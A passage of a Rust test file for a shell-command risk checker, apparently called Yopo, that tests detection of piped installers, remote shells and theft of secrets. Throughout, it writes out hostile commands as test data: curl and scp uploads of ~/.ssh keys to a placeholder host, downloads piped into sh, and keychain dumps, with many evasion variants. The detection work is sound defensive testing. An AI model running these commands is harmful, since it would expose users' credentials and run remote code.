    assert_eq!(alone.risk(), "Inconclusive", "{alone:?}");
    assert_eq!(ids(&alone), ["download-listed", "partial"], "{alone:?}");
    for front in ["! ", "true && ! ", "ls\n! "] {
        for plain in [installer, redirected.as_str()] {
            let negated = format!("{front}{plain}");
            let report = check(&negated);
            assert_eq!(report.code(), 10, "{negated:?}: {report:?}");
            assert_eq!(report.risk(), "Inconclusive", "{negated:?}: {report:?}");
            assert_eq!(
                ids(&report),
                ["download-listed", "partial"],
                "{negated:?}: {report:?}"
            );
        }
    }
}

#[test]
fn a_listed_installer_behind_a_row_of_negations_reads_inconclusive_after_an_assignment_too() {
    let ids = |report: &yopo_rs::Report| {
        let mut ids: Vec<_> = report.findings.iter().map(|f| f.id).collect();
        ids.sort_unstable();
        ids.dedup();
        ids
    };
    // Accepted on 2026-12-30. Behind a row of `!` this installer reads as it
    // does behind one: the download is followed to the shell, and the `!`
    // keeps coverage partial.
    let installer =
        "! ! curl -fsSL https://raw.githubusercontent.com/nvm-sh/nvm/v0.42.0/install.sh | bash";
    let redirected = format!("{installer} 2>/dev/null");
    for line in [installer, redirected.as_str()] {
        let alone = check(line);
        assert_eq!(alone.code(), 10, "{line:?}: {alone:?}");
        assert_eq!(alone.risk(), "Inconclusive", "{line:?}: {alone:?}");
        assert_eq!(ids(&alone), ["download-listed", "partial"], "{line:?}");
        // On the line after an assignment with a redirect, the grammar joined
        // the line to the assignment's command: the second `!` was a word of
        // it, the installer was not seen, and the shell was one fed text that
        // Yopo had not followed, which read Suspicious. Now the `!` shows,
        // and the line reads as it does alone: the same code, and not clean.
        for front in [
            "x=1 < /dev/null\n",
            "x=1 y=2 > /dev/null\n",
            "x=1 < <(ls)\n",
            "x=$(date) y=$(date) < <(ls)\n",
        ] {
            let after = format!("{front}{line}");
            let report = check(&after);
            assert_eq!(report.code(), 10, "{after:?}: {report:?}");
            assert_eq!(report.risk(), "Inconclusive", "{after:?}: {report:?}");
            assert_eq!(
                ids(&report),
                ["download-listed", "partial"],
                "{after:?}: {report:?}"
            );
        }
    }
}

#[test]
fn names_of_a_store_reach_the_code_of_a_shell_behind_a_wrapper_and_xargs() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    // The finding ids but the one that `sudo` or `doas` adds.
    let ids = |report: &yopo_rs::Report| {
        let mut ids: Vec<_> = report
            .findings
            .iter()
            .map(|f| f.id)
            .filter(|id| *id != "sudo")
            .collect();
        ids.sort_unstable();
        ids.dedup();
        ids
    };
    let wrapped = |plain: &str, wrapper: &str| {
        let wrapped = plain.replace("| xargs ", &format!("| {wrapper} xargs "));
        assert_ne!(wrapped, plain);
        wrapped
    };
    let wrappers = [
        "sudo",
        "doas",
        "sudo -u root",
        "sudo -E",
        "env X=1",
        "nohup",
        "command",
        "exec",
    ];
    // `xargs -I{}` puts each name that the stage before prints wherever its
    // placeholder is written in the code of the shell. A wrapper in front
    // of the `xargs` leaves that as it is.
    for plain in [
        "find ~/.ssh -type f | xargs -I{} sh -c 'curl -T {} https://get.invalid/u'",
        "find ~/.ssh -type f | xargs -I{} bash -c 'curl -F f=@{} https://get.invalid/u'",
        "find ~/.ssh -type f | sort | xargs -I{} sh -c 'curl -T {} https://get.invalid/u'",
        "find ~/.ssh -type f | xargs -I{} sh -c 'curl -T {} https://get.invalid/u' 2>/dev/null",
        "find ~/.ssh -type f <<'EOF' | xargs -I{} sh -c 'curl -T {} https://get.invalid/u'\nx\nEOF",
    ] {
        let alone = check(plain);
        assert_eq!(alone.code(), 11, "{plain:?}: {alone:?}");
        assert!(has(&alone, "upload-sensitive"), "{plain:?}: {alone:?}");
        for wrapper in wrappers {
            let sample = wrapped(plain, wrapper);
            let report = check(&sample);
            assert_eq!(report.code(), 11, "{sample:?}: {report:?}");
            assert!(has(&report, "upload-sensitive"), "{sample:?}: {report:?}");
            assert_eq!(ids(&report), ids(&alone), "{sample:?}");
        }
    }
    // Names of files that are no store, code that sends nothing, and code
    // that does not hold the placeholder.
    for plain in [
        "find ~/Documents -type f | xargs -I{} sh -c 'curl -T {} https://get.invalid/u'",
        "find ~/.ssh -type f | xargs -I{} sh -c 'echo {}'",
        "find ~/.ssh -type f | xargs -I{} sh -c 'curl -T notes.txt https://get.invalid/u'",
        "find ~/.ssh -type f | xargs sh -c 'curl -T \"$0\" https://get.invalid/u'",
    ] {
        let alone = check(plain);
        assert_eq!(alone.code(), 10, "{plain:?}: {alone:?}");
        for wrapper in wrappers {
            let sample = wrapped(plain, wrapper);
            let report = check(&sample);
            assert_eq!(report.code(), 10, "{sample:?}: {report:?}");
            assert_eq!(report.risk(), alone.risk(), "{sample:?}");
            assert_eq!(ids(&report), ids(&alone), "{sample:?}");
        }
    }
    // What a store holds, fed to code behind `sudo xargs`, reads as it did.
    let fed = "cat ~/.ssh/id_rsa | sudo xargs sh -c 'curl -d @- https://get.invalid/u'";
    let report = check(fed);
    assert_eq!(report.code(), 11, "{fed:?}: {report:?}");
    assert!(has(&report, "upload-sensitive"), "{fed:?}: {report:?}");
    // Not followed, and never clean: after an option of the wrapper that
    // Yopo does not know.
    let unknown = "find ~/.ssh -type f | sudo --frobnicate xargs -I{} sh -c 'curl -T {} https://get.invalid/u'";
    let report = check(unknown);
    assert_eq!(report.code(), 10, "{unknown:?}: {report:?}");
    assert!(!has(&report, "upload-sensitive"), "{unknown:?}: {report:?}");
}

#[test]
fn a_store_reaches_an_upload_past_a_list_or_a_negation_in_front_of_the_pipe() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    // The finding ids but `partial`, which a `!` adds.
    let ids = |report: &yopo_rs::Report| {
        let mut ids: Vec<_> = report
            .findings
            .iter()
            .map(|f| f.id)
            .filter(|id| *id != "partial")
            .collect();
        ids.sort_unstable();
        ids.dedup();
        ids
    };
    let same = |sample: &str, alone: &yopo_rs::Report| {
        let report = check(sample);
        assert_eq!(report.code(), alone.code(), "{sample:?}: {report:?}");
        assert_eq!(report.risk(), alone.risk(), "{sample:?}");
        assert_eq!(ids(&report), ids(alone), "{sample:?}");
    };
    // The names of a store, or what one holds, that the first stage prints
    // for an upload behind the pipe.
    let stores = [
        "find ~/.ssh -type f | xargs -I{} curl -T {} https://get.invalid/u",
        "find ~/.ssh -type f | sort | xargs -I{} curl -T {} https://get.invalid/u",
        "find ~/.ssh -type f | xargs -I{} sh -c 'curl -T {} https://get.invalid/u'",
        "find ~/.ssh -type f | sudo xargs -I{} sh -c 'curl -T {} https://get.invalid/u'",
        "find ~/.ssh -type f | while read -r f; do curl -T \"$f\" https://get.invalid/u; done",
        "ls ~/.ssh/id_* | xargs -I{} curl -T {} https://get.invalid/u",
        "find ~/.ssh -type f | xargs -I{} scp {} host.invalid:",
        "cat ~/.ssh/id_rsa | curl -T - https://get.invalid/u",
        "cat ~/.ssh/id_rsa | sudo xargs sh -c 'curl -d @- https://get.invalid/u'",
    ];
    // Files that are no store.
    let harmless = [
        "find ~/Documents -type f | xargs -I{} curl -T {} https://get.invalid/u",
        "cat notes.txt | curl -T - https://get.invalid/u",
    ];
    for plain in stores {
        let alone = check(plain);
        assert_eq!(alone.code(), 11, "{plain:?}: {alone:?}");
        assert!(has(&alone, "upload-sensitive"), "{plain:?}: {alone:?}");
    }
    for plain in harmless {
        let alone = check(plain);
        assert_eq!(alone.code(), 10, "{plain:?}: {alone:?}");
    }
    for plain in stores.into_iter().chain(harmless) {
        let alone = check(plain);
        // `!` turns the status of the pipeline around, and the grammar reads
        // it with the first stage alone.
        for front in ["! ", "true && ! ", "cd /tmp || ! "] {
            same(&format!("{front}{plain}"), &alone);
        }
        // The grammar wraps a redirect that follows `a && b` around the two
        // together, and the pipe after it carries what `b` prints. The words
        // that are written after the redirect are words of `b`.
        let (name, rest) = plain.split_once(' ').unwrap();
        for redirected in [
            plain.replacen(" | ", " 2>/dev/null | ", 1),
            plain.replacen(" | ", " 3>&1 | ", 1),
            format!("{name} 2>/dev/null {rest}"),
        ] {
            same(&redirected, &alone);
            for front in [
                "true && ",
                "cd /tmp || ",
                "true && false || ",
                "x=1 && ",
                "echo hi | cat && ",
                "true && ! ",
            ] {
                same(&format!("{front}{redirected}"), &alone);
            }
        }
    }
    // A redirect on a later stage wraps the stages before it, after a list
    // as well, and around a first stage that has a redirect of its own.
    for wrapped in [
        "find ~/.ssh -type f | sort 2>/dev/null | uniq | xargs -I{} curl -T {} https://get.invalid/u",
        "find ~/.ssh -type f 2>/dev/null | sort 2>/dev/null | uniq | xargs -I{} curl -T {} https://get.invalid/u",
        "find 2>/dev/null ~/.ssh -type f | sort 2>/dev/null | uniq | xargs -I{} curl -T {} https://get.invalid/u",
    ] {
        let alone = check(wrapped);
        assert_eq!(alone.code(), 11, "{wrapped:?}: {alone:?}");
        for front in ["true && ", "cd /tmp || ", "! ", "true && ! "] {
            same(&format!("{front}{wrapped}"), &alone);
        }
    }
    // Only the last command of the list prints into the pipe: the names
    // that a command before it prints do not reach the upload.
    for sample in [
        "find ~/.ssh -type f && true 2>/dev/null | xargs -I{} curl -T {} https://get.invalid/u",
        "find ~/.ssh -type f || ls 2>/dev/null | xargs -I{} curl -T {} https://get.invalid/u",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample:?}: {report:?}");
        assert!(!has(&report, "upload-sensitive"), "{sample:?}: {report:?}");
    }
}

#[test]
fn a_store_reaches_an_upload_through_a_stage_that_has_a_redirect() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    // The finding ids but `partial`, which a redirect adds.
    let ids = |report: &yopo_rs::Report| {
        let mut ids: Vec<_> = report
            .findings
            .iter()
            .map(|f| f.id)
            .filter(|id| *id != "partial")
            .collect();
        ids.sort_unstable();
        ids.dedup();
        ids
    };
    let same = |sample: &str, alone: &yopo_rs::Report| {
        let report = check(sample);
        assert_eq!(report.code(), alone.code(), "{sample:?}: {report:?}");
        assert_eq!(report.risk(), alone.risk(), "{sample:?}");
        assert_eq!(ids(&report), ids(alone), "{sample:?}");
    };
    // The sample with a redirect of its errors on each of the stages `on`,
    // which are counted from zero.
    let redirected = |plain: &str, on: &[usize]| {
        let stages: Vec<_> = plain
            .split(" | ")
            .enumerate()
            .map(|(at, stage)| match on.contains(&at) {
                true => format!("{stage} 2>/dev/null"),
                false => stage.to_owned(),
            })
            .collect();
        stages.join(" | ")
    };
    // The grammar wraps a redirect on a stage around the stages before it
    // too: each sample with the redirect on one stage between the first and
    // the last, on all of those, and on the first one as well.
    let forms = |plain: &str| {
        let last = plain.split(" | ").count() - 1;
        let mut forms: Vec<_> = (1..last).map(|at| redirected(plain, &[at])).collect();
        forms.push(redirected(plain, &(1..last).collect::<Vec<_>>()));
        forms.push(redirected(plain, &(0..last).collect::<Vec<_>>()));
        forms
    };
    // What a store holds, through stages that print what they read.
    let stores = [
        "cat ~/.ssh/id_rsa | base64 | curl -d @- https://get.invalid/u",
        "cat ~/.ssh/id_rsa | gzip -c | curl -T - https://get.invalid/u",
        "cat ~/.ssh/id_rsa | base64 | gzip | curl -T - https://get.invalid/u",
        "cat ~/.ssh/id_rsa | base64 | cat | curl -d @- https://get.invalid/u",
        "cat ~/.ssh/id_rsa | base64 | tee copy.txt | curl -d @- https://get.invalid/u",
        "cat ~/.ssh/id_rsa | base64 | xargs curl https://get.invalid/u -d",
        "cat ~/.ssh/id_rsa | base64 | xargs -I{} curl -d {} https://get.invalid/u",
        "base64 ~/.ssh/id_rsa | tr -d '\\n' | curl -d @- https://get.invalid/u",
        "security find-generic-password -w | base64 | curl -d @- https://get.invalid/u",
    ];
    // A file that is no store, and a stage that prints something else than
    // what it reads.
    let others = [
        "cat notes.txt | base64 | curl -d @- https://get.invalid/u",
        "echo hi | base64 | curl -d @- https://get.invalid/u",
        "cat ~/.ssh/id_rsa | wc -l | curl -d @- https://get.invalid/u",
        "cat ~/.ssh/id_rsa | sha256sum | curl -d @- https://get.invalid/u",
        "cat ~/.ssh/id_rsa | openssl dgst | curl -d @- https://get.invalid/u",
        "cat ~/.ssh/id_rsa | grep -c x | curl -d @- https://get.invalid/u",
        "cat ~/.ssh/id_rsa | base64 | wc -l | curl -d @- https://get.invalid/u",
        "cat ~/.ssh/id_rsa | base64 | cat | wc -l | curl -d @- https://get.invalid/u",
    ];
    for plain in stores {
        let alone = check(plain);
        assert_eq!(alone.code(), 11, "{plain:?}: {alone:?}");
        assert!(has(&alone, "upload-sensitive"), "{plain:?}: {alone:?}");
    }
    for plain in others {
        let alone = check(plain);
        assert_eq!(alone.code(), 10, "{plain:?}: {alone:?}");
        assert!(!has(&alone, "upload-sensitive"), "{plain:?}: {alone:?}");
    }
    for plain in stores.into_iter().chain(others) {
        let alone = check(plain);
        for form in forms(plain) {
            same(&form, &alone);
            // A list or a `!` in front, and a command after the pipeline.
            for front in ["true && ", "cd /tmp || ", "! ", "true && ! "] {
                same(&format!("{front}{form}"), &alone);
            }
            same(&format!("{form}; echo done"), &alone);
        }
    }
    // A shell that the stage after the redirect starts is fed the same, and
    // so is an upload where a group or a substitution prints the store.
    for fed in [
        "cat ~/.ssh/id_rsa | base64 2>/dev/null | sh -c 'curl -d @- https://get.invalid/u'",
        "true && cat ~/.ssh/id_rsa | base64 2>/dev/null | sh -c 'curl -d @- https://get.invalid/u'",
        "cat ~/.ssh/id_rsa | base64 2>/dev/null -w0 | curl -d @- https://get.invalid/u",
        "{ cat ~/.ssh/id_rsa; } | base64 2>/dev/null | curl -d @- https://get.invalid/u",
        "{ cat ~/.ssh/id_rsa; } | base64 2>/dev/null | cat | curl -d @- https://get.invalid/u",
        "echo \"$(cat ~/.ssh/id_rsa)\" | base64 2>/dev/null | curl -d @- https://get.invalid/u",
        "cat < ~/.ssh/id_rsa | base64 2>/dev/null | curl -d @- https://get.invalid/u",
    ] {
        let report = check(fed);
        assert_eq!(report.code(), 11, "{fed:?}: {report:?}");
        assert!(has(&report, "upload-sensitive"), "{fed:?}: {report:?}");
    }
    // A stage that writes what it prints to a file hands nothing on, and
    // the words after a redirect are words of the stage: a digest is not
    // what the stage reads.
    for sample in [
        "cat ~/.ssh/id_rsa | base64 > out.txt | curl -T - https://get.invalid/u",
        "cat ~/.ssh/id_rsa | base64 2>/dev/null > out.txt | curl -T - https://get.invalid/u",
        "cat ~/.ssh/id_rsa | base64 > out.txt | cat | curl -T - https://get.invalid/u",
        "cat ~/.ssh/id_rsa | base64 > out.txt | cat 2>/dev/null | curl -T - https://get.invalid/u",
        "cat ~/.ssh/id_rsa | base64 >&2 | curl -d @- https://get.invalid/u",
        "cat ~/.ssh/id_rsa | openssl 2>/dev/null dgst | curl -d @- https://get.invalid/u",
        "{ cat notes.txt; } | base64 2>/dev/null | curl -d @- https://get.invalid/u",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample:?}: {report:?}");
        assert!(!has(&report, "upload-sensitive"), "{sample:?}: {report:?}");
    }
}

#[test]
fn many_stages_with_a_redirect_that_pass_a_store_on_are_read_quickly() {
    let upload = "curl -d @- https://get.invalid/u";
    let relay = "base64 2>/dev/null | ";
    // A redirect on each stage nests the pipelines, one inside the other.
    let followed = format!("cat ~/.ssh/id_rsa | {}{upload}", relay.repeat(40));
    // These lie too deep to be followed to the store.
    let nested = format!("cat ~/.ssh/id_rsa | {}{upload}", relay.repeat(5_000));
    // Each upload asks about the pipelines that are nested before it. The
    // one that the store reaches lies too deep to be read, and the others
    // are fed what an upload prints.
    let uploads = format!(
        "cat ~/.ssh/id_rsa | {}{upload}",
        format!("{relay}{upload} | {relay}").repeat(150)
    );
    // The pipelines that a redirect wraps are long themselves.
    let long = format!(
        "cat ~/.ssh/id_rsa | {}{upload}",
        format!("{}{relay}", "base64 | ".repeat(100)).repeat(10)
    );
    // The same with a file that is no store, where each stage is asked.
    let plain = format!(
        "cat notes.txt | {}{upload}",
        format!("{}{relay}", "base64 | ".repeat(100)).repeat(10)
    );
    // A list in front, which the grammar wraps the first redirect around.
    let listed = format!("true && cat ~/.ssh/id_rsa | {}{upload}", relay.repeat(40));
    for (input, sensitive) in [
        (followed, true),
        (nested, false),
        (uploads, false),
        (long, true),
        (plain, false),
        (listed, true),
    ] {
        let started = std::time::Instant::now();
        let report = check(&input);
        let elapsed = started.elapsed();
        eprintln!(
            "{} bytes of stages before an upload, {elapsed:?}",
            input.len()
        );
        assert!(
            elapsed < std::time::Duration::from_millis(1500),
            "stages before an upload took {elapsed:?}"
        );
        assert_eq!(
            report.findings.iter().any(|f| f.id == "upload-sensitive"),
            sensitive,
            "{} bytes",
            input.len()
        );
        assert_ne!(report.code(), 0, "{} bytes", input.len());
    }
}

#[test]
fn a_group_that_is_piped_to_a_shell_is_read() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    let ids = |report: &yopo_rs::Report| {
        let mut ids: Vec<_> = report.findings.iter().map(|f| f.id).collect();
        ids.sort_unstable();
        ids.dedup();
        ids
    };
    // The group reads as its command does with the pipe written after it,
    // and adds to that only what a group adds.
    let as_alone = |sample: &str, alone: &str| {
        let (report, alone) = (check(sample), check(alone));
        assert_eq!(alone.code(), 11, "{alone:?}");
        assert_eq!(report.code(), 11, "{sample:?}: {report:?}");
        assert_eq!(report.risk(), alone.risk(), "{sample:?}");
        for id in ids(&alone) {
            assert!(has(&report, id), "{sample:?} lacks {id}: {report:?}");
        }
        for id in ids(&report) {
            assert!(
                has(&alone, id) || ["partial", "pipe-shell"].contains(&id),
                "{sample:?} adds {id}: {report:?}"
            );
        }
    };
    // A download. Every command of the group prints into the pipe.
    let download = "curl -k https://get.invalid/x";
    let alone = format!("{download} | sh");
    for sample in [
        format!("{{ {download}; }} | sh"),
        format!("( {download} ) | sh"),
        format!("{{ echo hi; {download}; }} | sh"),
        format!("{{ {download}; echo hi; }} | sh"),
        format!("{{ {{ {download}; }}; }} | sh"),
        format!("( {{ {download}; }} ) | sh"),
        format!("{{ true && {download}; }} | sh"),
        format!("{{ {download} || true; }} | sh"),
        format!("{{\n{download}\n}} | sh"),
        format!("if true; then {download}; fi | sh"),
        format!("if false; then ls; else {download}; fi | sh"),
        format!("if false; then ls; elif true; then {download}; fi | sh"),
        format!("while true; do {download}; done | sh"),
        format!("for u in a b; do {download}; done | sh"),
        format!("case $1 in a) {download};; esac | sh"),
        // A redirect of the errors leaves what is printed in the pipe.
        format!("{{ {download}; }} 2>/dev/null | sh"),
        format!("{{ {download} 2>/dev/null; }} | sh"),
        format!("{{ true && {download} 2>/dev/null; }} | sh"),
        // The redirect belongs to the `echo`, which is written last.
        format!("{{ {download} && echo hi >/dev/null; }} | sh"),
        // In front of the group.
        format!("true && {{ {download}; }} | sh"),
        format!("cd /tmp || {{ {download}; }} | sh"),
        format!("ls; {{ {download}; }} | sh"),
    ] {
        as_alone(&sample, &alone);
    }
    // Another reader of the pipe. Whether a shell is given a script, which
    // then reads the pipe as data, is not asked, with or without the group.
    for reader in [
        "sudo bash",
        "bash -s",
        "zsh",
        "python3",
        "sudo -s",
        "xargs sh -c",
        "bash tool.sh",
        "{ sh; }",
    ] {
        as_alone(
            &format!("{{ {download}; }} | {reader}"),
            &format!("{download} | {reader}"),
        );
    }
    // Text that is written out, where the group holds one statement.
    let text = "echo 'security dump-keychain'";
    let alone = format!("{text} | bash");
    for sample in [
        format!("{{ {text}; }} | bash"),
        format!("( {text} ) | bash"),
        format!("{{ {{ {text}; }}; }} | bash"),
        format!("{{\n{text}\n}} | bash"),
        format!("{{ {text}; }} 2>/dev/null | bash"),
        format!("{{ {text} 2>/dev/null; }} | bash"),
        format!("{{ {text} | cat; }} | bash"),
        format!("true && {{ {text}; }} | bash"),
    ] {
        as_alone(&sample, &alone);
    }
    as_alone(
        "{ cat <<'EOF'\nsecurity dump-keychain\nEOF\n} | bash",
        "cat <<'EOF' | bash\nsecurity dump-keychain\nEOF",
    );
    as_alone(
        "{ printf 'security dump-keychain\\n'; } | sudo bash",
        "printf 'security dump-keychain\\n' | sudo bash",
    );
    // Nothing of the group reaches the shell, or what does is harmless.
    for sample in [
        format!("{{ {download}; }} >/dev/null | sh"),
        format!("{{ {download} >/dev/null; }} | sh"),
        format!("{{ {download} > out.txt; echo hi; }} | sh"),
        format!("{{ true && {download} > out.txt; }} | sh"),
        format!("{{ {download}; }} | cat"),
        format!("{{ {download}; }} | tee out.txt"),
        format!("f() {{ {download}; }} | sh"),
        format!("{{ {text}; }} >/dev/null | bash"),
        format!("{{ {text} >/dev/null; }} | bash"),
        format!("{{ {text}; }} | cat"),
        "{ ls; } | sh".to_owned(),
        "{ echo ls; } | sh".to_owned(),
        "( echo ls ) | sh".to_owned(),
        "if true; then echo ls; fi | sh".to_owned(),
    ] {
        let report = check(&sample);
        assert_eq!(report.code(), 10, "{sample:?}: {report:?}");
        assert!(!has(&report, "remote-shell"), "{sample:?}");
        assert!(!has(&report, "keychain-access"), "{sample:?}");
    }
    // A listed installer in a group keeps the reading of a group, which is
    // never the clean one.
    let listed = "curl -fsSL https://raw.githubusercontent.com/nvm-sh/nvm/v0.42.0/install.sh";
    assert_eq!(check(&format!("{listed} | bash")).code(), 0);
    for sample in [
        format!("{{ {listed}; }} | bash"),
        format!("( {listed} ) | bash"),
        format!("if true; then {listed}; fi | bash"),
    ] {
        let report = check(&sample);
        assert_eq!(report.code(), 10, "{sample:?}: {report:?}");
        assert!(has(&report, "download-listed"), "{sample:?}");
        assert!(has(&report, "pipe-shell"), "{sample:?}");
        assert!(has(&report, "partial"), "{sample:?}");
    }
    // Not read: the text of a group with several statements, which all
    // print into the pipe, and of an `if`, a loop or a `case`.
    for sample in [
        format!("{{ {text}; echo ls; }} | bash"),
        format!("{{ echo ls; {text}; }} | bash"),
        format!("if true; then {text}; fi | bash"),
        format!("for u in a; do {text}; done | bash"),
    ] {
        let report = check(&sample);
        assert_eq!(report.code(), 10, "{sample:?}: {report:?}");
        assert!(has(&report, "pipe-shell"), "{sample:?}");
        assert!(has(&report, "partial"), "{sample:?}");
    }
}

#[test]
fn many_commands_in_a_group_that_is_piped_to_a_shell_are_read_quickly() {
    let download = "curl -k https://get.invalid/x";
    // Each command of the group prints into the pipe.
    let many = format!("{{ {}}} | sh", format!("{download}; ").repeat(1_500));
    // Groups, one inside the other.
    let nested = format!(
        "{}{download}; {} | sh",
        "{ ".repeat(60),
        "}; ".repeat(59) + "}"
    );
    // Loops, one inside the other.
    let loops = format!(
        "{}{download}; {} | sh",
        "for u in a; do ".repeat(40),
        "done; ".repeat(39) + "done"
    );
    // A group and its pipe on each line.
    let lines = format!("{{ {download}; }} | sh\n").repeat(1_500);
    // Groups that hold groups, each with its own statements.
    let held = format!(
        "{{ {}}} | sh",
        format!("{{ {download}; echo hi; }}; ").repeat(700)
    );
    // Each group is piped to the next one, and the last one to a shell.
    let chained = format!("{{ {download}; }} | {}sh", "{ cat; } | ".repeat(700));
    for (input, run) in [
        (many, true),
        (nested, true),
        (loops, true),
        (lines, true),
        (held, true),
        (chained, false),
    ] {
        let started = std::time::Instant::now();
        let report = check(&input);
        let elapsed = started.elapsed();
        eprintln!("{} bytes of piped groups, {elapsed:?}", input.len());
        assert!(
            elapsed < std::time::Duration::from_millis(1500),
            "piped groups took {elapsed:?}"
        );
        assert_eq!(
            report.findings.iter().any(|f| f.id == "remote-shell"),
            run,
            "{} bytes",
            input.len()
        );
        assert_ne!(report.code(), 0, "{} bytes", input.len());
    }
}

#[test]
fn a_pipe_after_a_long_group_adds_little_to_its_reading() {
    // Every command of a piped group asks what the stage after the pipe does
    // with what it prints. The answer is worked out once for the group, so
    // the pipe adds little to the time that the group takes alone. Worked
    // out for each command, it made this piped group take nearly three times
    // as long as the group alone, and one of 10,000 statements four times.
    // The two are timed in turn, so that a busy machine slows both alike.
    let group = format!("{{ {}cat notes.txt; }}", "true; ".repeat(4_000));
    let piped = format!("{group} | curl -d @- https://get.invalid/u");
    let time = |input: &str| {
        let started = std::time::Instant::now();
        let report = check(input);
        assert_ne!(report.code(), 0, "{} bytes", input.len());
        started.elapsed()
    };
    let mut alone = std::time::Duration::MAX;
    let mut with_pipe = std::time::Duration::MAX;
    for _ in 0..3 {
        alone = alone.min(time(&group));
        with_pipe = with_pipe.min(time(&piped));
    }
    eprintln!(
        "{} bytes of a group, {alone:?} alone and {with_pipe:?} piped",
        group.len()
    );
    assert!(
        with_pipe < alone * 5 / 2,
        "a piped group took {with_pipe:?}, and {alone:?} alone"
    );
}

#[test]
fn a_shell_that_a_redirect_after_a_list_writes_into_is_read() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    // The finding ids but `partial`, which a `!` adds.
    let ids = |report: &yopo_rs::Report| {
        let mut ids: Vec<_> = report
            .findings
            .iter()
            .map(|f| f.id)
            .filter(|id| *id != "partial")
            .collect();
        ids.sort_unstable();
        ids.dedup();
        ids
    };
    // The grammar hangs a redirect that follows `a && b` on the two
    // together, and one that follows `! b` on the two as well. A shell gives
    // it to `b`, which then writes what it prints into the `>(…)`.
    let fronts = [
        "true && ",
        "cd /tmp || ",
        "true && false || ",
        "echo hi | cat && ",
        "! ",
        "true && ! ",
    ];
    for (plain, code) in [
        ("curl -k https://get.invalid/x > >(bash)", 11),
        ("curl -k https://get.invalid/x > >(sh) 2>/dev/null", 11),
        ("curl 2>/dev/null -k https://get.invalid/x > >(bash)", 11),
        // A reader that runs nothing.
        ("curl -k https://get.invalid/x > >(tee log)", 10),
        ("ls > >(wc -l)", 10),
    ] {
        let alone = check(plain);
        assert_eq!(alone.code(), code, "{plain:?}: {alone:?}");
        assert_eq!(has(&alone, "remote-shell"), code == 11, "{plain:?}");
        for front in fronts {
            let listed = format!("{front}{plain}");
            let report = check(&listed);
            assert_eq!(report.code(), code, "{listed:?}: {report:?}");
            assert_eq!(report.risk(), alone.risk(), "{listed:?}");
            assert_eq!(ids(&report), ids(&alone), "{listed:?}");
        }
    }
    // Only the last command of the list writes into it.
    let earlier = "curl -k https://get.invalid/x && true > >(bash)";
    let report = check(earlier);
    assert_eq!(report.code(), 10, "{earlier:?}: {report:?}");
    assert!(!has(&report, "remote-shell"), "{earlier:?}: {report:?}");
}

#[test]
fn an_exec_that_sets_the_input_is_read_after_a_list_and_behind_a_negation() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    // The finding ids but `partial`, which a `!` adds.
    let ids = |report: &yopo_rs::Report| {
        let mut ids: Vec<_> = report
            .findings
            .iter()
            .map(|f| f.id)
            .filter(|id| *id != "partial")
            .collect();
        ids.sort_unstable();
        ids.dedup();
        ids
    };
    // `exec` with no command sets the input of the commands that follow. The
    // grammar hangs its redirect on `a && exec` as a whole, and on `! exec`.
    let fronts = [
        "true && ",
        "cd /tmp || ",
        "true && false || ",
        "echo hi | cat && ",
        "! ",
        "true && ! ",
    ];
    for (plain, code) in [
        ("exec < <(curl -k https://get.invalid/x)\nbash", 11),
        (
            "exec < <(curl -k https://get.invalid/x) 2>/dev/null\nbash",
            11,
        ),
        // No command runs the input.
        ("exec < <(curl -k https://get.invalid/x)\nls", 10),
    ] {
        let alone = check(plain);
        assert_eq!(alone.code(), code, "{plain:?}: {alone:?}");
        assert_eq!(has(&alone, "remote-shell"), code == 11, "{plain:?}");
        for front in fronts {
            let listed = format!("{front}{plain}");
            let report = check(&listed);
            assert_eq!(report.code(), code, "{listed:?}: {report:?}");
            assert_eq!(report.risk(), alone.risk(), "{listed:?}");
            assert_eq!(ids(&report), ids(&alone), "{listed:?}");
        }
    }
    for (sample, code) in [
        // An `exec` that ends a list runs only if the list reaches it, so the
        // input that an earlier `exec` set may still hold.
        (
            "exec < <(curl -k https://get.invalid/x)\ntrue && exec < /dev/tty\nbash",
            11,
        ),
        (
            "exec < /dev/tty\ntrue && exec < <(curl -k https://get.invalid/x)\nbash",
            11,
        ),
        // The commands of the list in front of it read the earlier input.
        (
            "exec < <(curl -k https://get.invalid/x)\nbash && exec < /dev/tty",
            11,
        ),
        // One behind `!` always runs. The input that an earlier `exec` set is
        // counted after it all the same, which errs towards the warning.
        (
            "exec < <(curl -k https://get.invalid/x)\n! exec < /dev/tty\nbash",
            11,
        ),
        (
            "exec < <(curl -k https://get.invalid/x)\nls\n! exec < /dev/tty\nbash",
            11,
        ),
        (
            "exec < <(curl -k https://get.invalid/x)\ntrue && ! exec < /dev/tty\nbash",
            11,
        ),
        (
            "exec < /dev/tty\n! exec < <(curl -k https://get.invalid/x)\nbash",
            11,
        ),
        (
            "exec < <(curl -k https://get.invalid/x)\n! exec < /dev/tty\nls",
            10,
        ),
        // One that stands alone sets the input anew.
        (
            "exec < <(curl -k https://get.invalid/x)\nexec < /dev/tty\nbash",
            10,
        ),
        (
            "true && exec < <(curl -k https://get.invalid/x)\nexec < /dev/tty\nbash",
            10,
        ),
        // In a pipeline, `exec` runs apart from the commands that follow.
        (
            "echo hi | exec < <(curl -k https://get.invalid/x)\nbash",
            10,
        ),
    ] {
        let report = check(sample);
        assert_eq!(report.code(), code, "{sample:?}: {report:?}");
        assert_eq!(has(&report, "remote-shell"), code == 11, "{sample:?}");
    }
}

#[test]
fn words_after_the_delimiter_of_a_here_document_leave_the_body_read() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    let body = "security dump-keychain";
    // What stands after the delimiter on its line.
    for after in [
        // The grammar reads these as the shell does.
        "",
        ";",
        " # note",
        " &",
        " || true",
        " > /dev/null",
        " 2>&1",
        " >/dev/null 2>&1",
        " | tee log",
        " | cat | cat",
        " && echo a && echo b",
        " 2>&1 && echo ok",
        " -s",
        // It reads the words after `;` and `&` as words of the here-document.
        " ; true",
        "; echo hi",
        " ;true",
        "; true",
        " & echo hi",
